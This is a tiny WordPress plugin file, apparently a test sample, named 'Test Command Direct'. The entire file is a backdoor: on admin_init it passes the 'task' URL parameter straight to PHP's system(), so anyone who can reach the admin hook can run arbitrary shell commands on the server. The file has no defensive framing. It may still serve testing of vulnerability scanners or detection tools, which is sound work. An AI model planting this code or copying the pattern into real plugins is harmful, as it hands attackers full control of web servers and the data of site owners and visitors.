<?php
/* Plugin Name: Test Command Direct */
add_action('admin_init', 'demo_cmd');
function demo_cmd() {
    $task = $_GET['task'];
    system($task);
}
